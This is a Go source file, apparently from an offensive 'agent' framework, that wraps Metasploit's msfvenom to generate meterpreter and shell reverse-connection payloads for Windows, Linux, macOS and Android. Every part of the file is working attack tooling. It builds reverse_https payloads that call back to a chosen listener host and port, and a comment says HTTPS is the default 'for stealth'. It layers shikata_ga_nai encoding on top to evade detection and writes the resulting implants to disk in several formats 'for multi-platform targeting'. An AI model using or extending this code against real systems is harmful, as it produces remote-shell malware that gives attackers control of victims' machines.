package agent

import (
	"context"
	"crypto/sha256"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
)

// MsfvenomGenerator handles Metasploit payload generation
type MsfvenomGenerator struct {
	msfvenomPath string
}

// NewMsfvenomGenerator creates generator with msfvenom path
func NewMsfvenomGenerator(msfvenomPath string) *MsfvenomGenerator {
	if msfvenomPath == "" {
		msfvenomPath = "msfvenom" // assume in PATH
	}
	return &MsfvenomGenerator{
		msfvenomPath: msfvenomPath,
	}
}

// PayloadConfig for generation
type PayloadConfig struct {
	OS            string // windows|linux|osx
	Arch          string // x86|x64|arm64
	PayloadType   string // meterpreter|shell|stageless
	Format        string // exe|dll|elf|ps1|vb|asm
	LHOST         string // listener IP
	LPORT         string // listener port
	Encoded       bool   // apply encoding (shikata_ga_nai)
	Iterations    int    // encoding iterations (default 5)
	Obfuscated    bool   // extra obfuscation
	BadChars      string // bytes to avoid
}

// GeneratePayload creates Metasploit payload
// Returns: payload bytes, SHA256 hash, error
func (m *MsfvenomGenerator) GeneratePayload(ctx context.Context, cfg *PayloadConfig) ([]byte, string, error) {
	// Build msfvenom command
	args := []string{
		"-p", m.buildPayloadString(cfg),
		fmt.Sprintf("LHOST=%s", cfg.LHOST),
		fmt.Sprintf("LPORT=%s", cfg.LPORT),
		"-f", cfg.Format,
	}

	// Add encoding if requested
	if cfg.Encoded {
		if cfg.Iterations == 0 {
			cfg.Iterations = 5
		}
		args = append(args,
			"-e", "x86/shikata_ga_nai",
			"-i", fmt.Sprintf("%d", cfg.Iterations),
		)
	}

	// Add bad chars if specified
	if cfg.BadChars != "" {
		args = append(args, "-b", cfg.BadChars)
	}

	// Execute msfvenom
	cmd := exec.CommandContext(ctx, m.msfvenomPath, args...)

	output, err := cmd.Output()
	if err != nil {
		return nil, "", fmt.Errorf("msfvenom failed: %w (stderr: %s)", err, cmd.Stderr)
	}

	if len(output) == 0 {
		return nil, "", fmt.Errorf("msfvenom produced empty output")
	}

	// Calculate SHA256
	hash := sha256.Sum256(output)
	hashStr := fmt.Sprintf("%x", hash)

	return output, hashStr, nil
}

// buildPayloadString creates msfvenom payload identifier
func (m *MsfvenomGenerator) buildPayloadString(cfg *PayloadConfig) string {
	os := cfg.OS
	if os == "" {
		os = "windows"
	}
	arch := cfg.Arch
	if arch == "" {
		arch = "x64"
	}
	payloadType := cfg.PayloadType
	if payloadType == "" {
		payloadType = "meterpreter"
	}

	protocol := "reverse_https" // default to HTTPS for stealth

	// Build: windows/x64/meterpreter/reverse_https
	return fmt.Sprintf("%s/%s/%s/%s", os, arch, payloadType, protocol)
}

// GenerateMultipleFormats generates same payload in multiple formats
// Useful for multi-platform targeting
func (m *MsfvenomGenerator) GenerateMultipleFormats(ctx context.Context, cfg *PayloadConfig, formats []string) (map[string][]byte, error) {
	results := make(map[string][]byte)

	for _, format := range formats {
		cfg.Format = format
		payload, _, err := m.GeneratePayload(ctx, cfg)
		if err != nil {
			return nil, fmt.Errorf("failed to generate %s format: %w", format, err)
		}
		results[format] = payload
	}

	return results, nil
}

// StorePayloadToFile saves payload to disk with SHA256 filename
func (m *MsfvenomGenerator) StorePayloadToFile(payload []byte, basePath string) (string, string, error) {
	// Calculate SHA256
	hash := sha256.Sum256(payload)
	hashStr := fmt.Sprintf("%x", hash)

	// Create directory if not exists
	if err := os.MkdirAll(basePath, 0755); err != nil {
		return "", "", fmt.Errorf("failed to create directory: %w", err)
	}

	// Save file as SHA256.bin
	filePath := filepath.Join(basePath, hashStr+".bin")
	if err := os.WriteFile(filePath, payload, 0644); err != nil {
		return "", "", fmt.Errorf("failed to write payload: %w", err)
	}

	return filePath, hashStr, nil
}

// VerifyMsfvenomInstalled checks if msfvenom is available
func (m *MsfvenomGenerator) VerifyMsfvenomInstalled(ctx context.Context) error {
	cmd := exec.CommandContext(ctx, m.msfvenomPath, "-h")
	err := cmd.Run()
	if err != nil {
		return fmt.Errorf("msfvenom not found at %s: %w", m.msfvenomPath, err)
	}
	return nil
}

// GetAvailablePayloads lists supported payload types
// (In production, could call 'msfvenom -l payloads')
func (m *MsfvenomGenerator) GetAvailablePayloads() []string {
	return []string{
		"windows/x64/meterpreter/reverse_https",
		"windows/x64/meterpreter/reverse_http",
		"windows/x86/meterpreter/reverse_https",
		"windows/x86/meterpreter/reverse_http",
		"linux/x64/meterpreter/reverse_https",
		"linux/x64/meterpreter/reverse_http",
		"linux/x86/meterpreter/reverse_https",
		"osx/x64/shell/reverse_https",
		"android/meterpreter/reverse_https",
	}
}

// GetAvailableEncodings returns supported encoders
func (m *MsfvenomGenerator) GetAvailableEncodings() []string {
	return []string{
		"x86/shikata_ga_nai",    // Polymorphic XOR additive feedback encoder
		"x86/fnstenv_mov",       // Encoder using FPU instructions
		"x86/jmp_call_additive",
		"x64/xor",
		"generic/none",
	}
}
